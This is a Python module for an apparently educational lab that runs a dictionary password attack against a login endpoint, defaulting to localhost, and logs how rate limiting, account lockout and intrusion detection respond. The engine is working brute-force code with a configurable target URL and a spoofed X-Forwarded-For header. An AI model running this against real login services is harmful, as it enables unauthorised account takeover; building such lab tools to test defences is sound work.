import asyncio
import time
import httpx
from typing import List, Optional, Callable, Dict, Any
from app.attack.metrics import MetricsCollector
from app.core.config import settings

class DictionaryAttackEngine:
    def __init__(
        self,
        target_url: str = "http://127.0.0.1:8000/api/auth/login",
        username: str = settings.DEFAULT_TARGET_USERNAME,
        wordlist: Optional[List[str]] = None,
        delay_ms: int = 50,
        stop_on_success: bool = True,
        headers: Optional[Dict[str, str]] = None
    ):
        self.target_url = target_url
        self.username = username
        self.wordlist = wordlist or []
        self.delay_ms = delay_ms
        self.stop_on_success = stop_on_success
        self.headers = headers or {"User-Agent": "DictionaryAttackEmulator/1.0", "X-Forwarded-For": "192.168.1.105"}
        
        self.metrics = MetricsCollector()
        self.is_running = False
        self.should_stop = False
        self.current_attempt = 0

    def stop(self):
        self.should_stop = True
        self.is_running = False

    async def execute(
        self,
        on_attempt: Optional[Callable[[Dict[str, Any]], Any]] = None,
        direct_auth_fn: Optional[Callable[[str, str, str], Dict[str, Any]]] = None
    ) -> dict:
        """
        Executes dictionary attack over the wordlist.
        Can use direct internal auth function if target is self and server loop is single-threaded,
        or asynchronous HTTP requests via httpx.
        """
        self.is_running = True
        self.should_stop = False
        self.current_attempt = 0
        self.metrics.start()

        client = httpx.AsyncClient(timeout=5.0)

        try:
            for idx, candidate in enumerate(self.wordlist, start=1):
                if self.should_stop:
                    break

                self.current_attempt = idx
                start_t = time.perf_counter()
                
                status = "FAILED"
                http_status = 401
                defense_trigger = None
                detail_msg = "Invalid credentials"

                if direct_auth_fn:
                    # Keep synchronous database and password work off the event loop.
                    res = await asyncio.to_thread(
                        direct_auth_fn,
                        self.username,
                        candidate,
                        self.headers.get("X-Forwarded-For", "192.168.1.105")
                    )
                    status = res.get("status", "FAILED")
                    http_status = res.get("http_status", 401)
                    defense_trigger = res.get("defense_trigger")
                    detail_msg = res.get("message", "")
                else:
                    # Network HTTP POST
                    try:
                        resp = await client.post(
                            self.target_url,
                            json={"username": self.username, "password": candidate},
                            headers=self.headers
                        )
                        http_status = resp.status_code
                        data = resp.json() if resp.headers.get("content-type", "").startswith("application/json") else {}

                        if http_status == 200:
                            status = "SUCCESS"
                            detail_msg = "Authentication succeeded"
                        elif http_status == 429:
                            status = "RATE_LIMITED"
                            defense_trigger = "RateLimiter"
                            detail_msg = data.get("detail", "Too Many Requests")
                        elif http_status == 423:
                            status = "LOCKED_OUT"
                            defense_trigger = "AccountLockout"
                            detail_msg = data.get("detail", "Account Locked")
                        elif http_status == 403:
                            status = "IDS_BLOCKED"
                            defense_trigger = "IntrusionDetection"
                            detail_msg = data.get("detail", "Blocked by Intrusion Detection System")
                        else:
                            status = "FAILED"
                            detail_msg = data.get("detail", "Authentication failed")
                    except Exception as e:
                        http_status = 503
                        status = "ERROR"
                        detail_msg = f"Connection error: {str(e)}"

                latency_ms = round((time.perf_counter() - start_t) * 1000, 2)
                self.metrics.record_attempt(status, http_status, candidate if status == "SUCCESS" else None)

                attempt_event = {
                    "attempt": idx,
                    "total": len(self.wordlist),
                    "username": self.username,
                    "candidate_password": candidate,
                    "status": status,
                    "http_status": http_status,
                    "latency_ms": latency_ms,
                    "defense_trigger": defense_trigger,
                    "message": detail_msg,
                    "timestamp": time.time(),
                    "rps": self.metrics.attempts_per_second
                }

                if on_attempt:
                    if asyncio.iscoroutinefunction(on_attempt):
                        await on_attempt(attempt_event)
                    else:
                        on_attempt(attempt_event)

                if status == "SUCCESS" and self.stop_on_success:
                    break

                if self.delay_ms > 0:
                    await asyncio.sleep(self.delay_ms / 1000.0)

        finally:
            await client.aclose()
            self.metrics.stop()
            self.is_running = False

        summary = self.metrics.get_summary()
        summary["username"] = self.username
        summary["target_url"] = self.target_url
        return summary
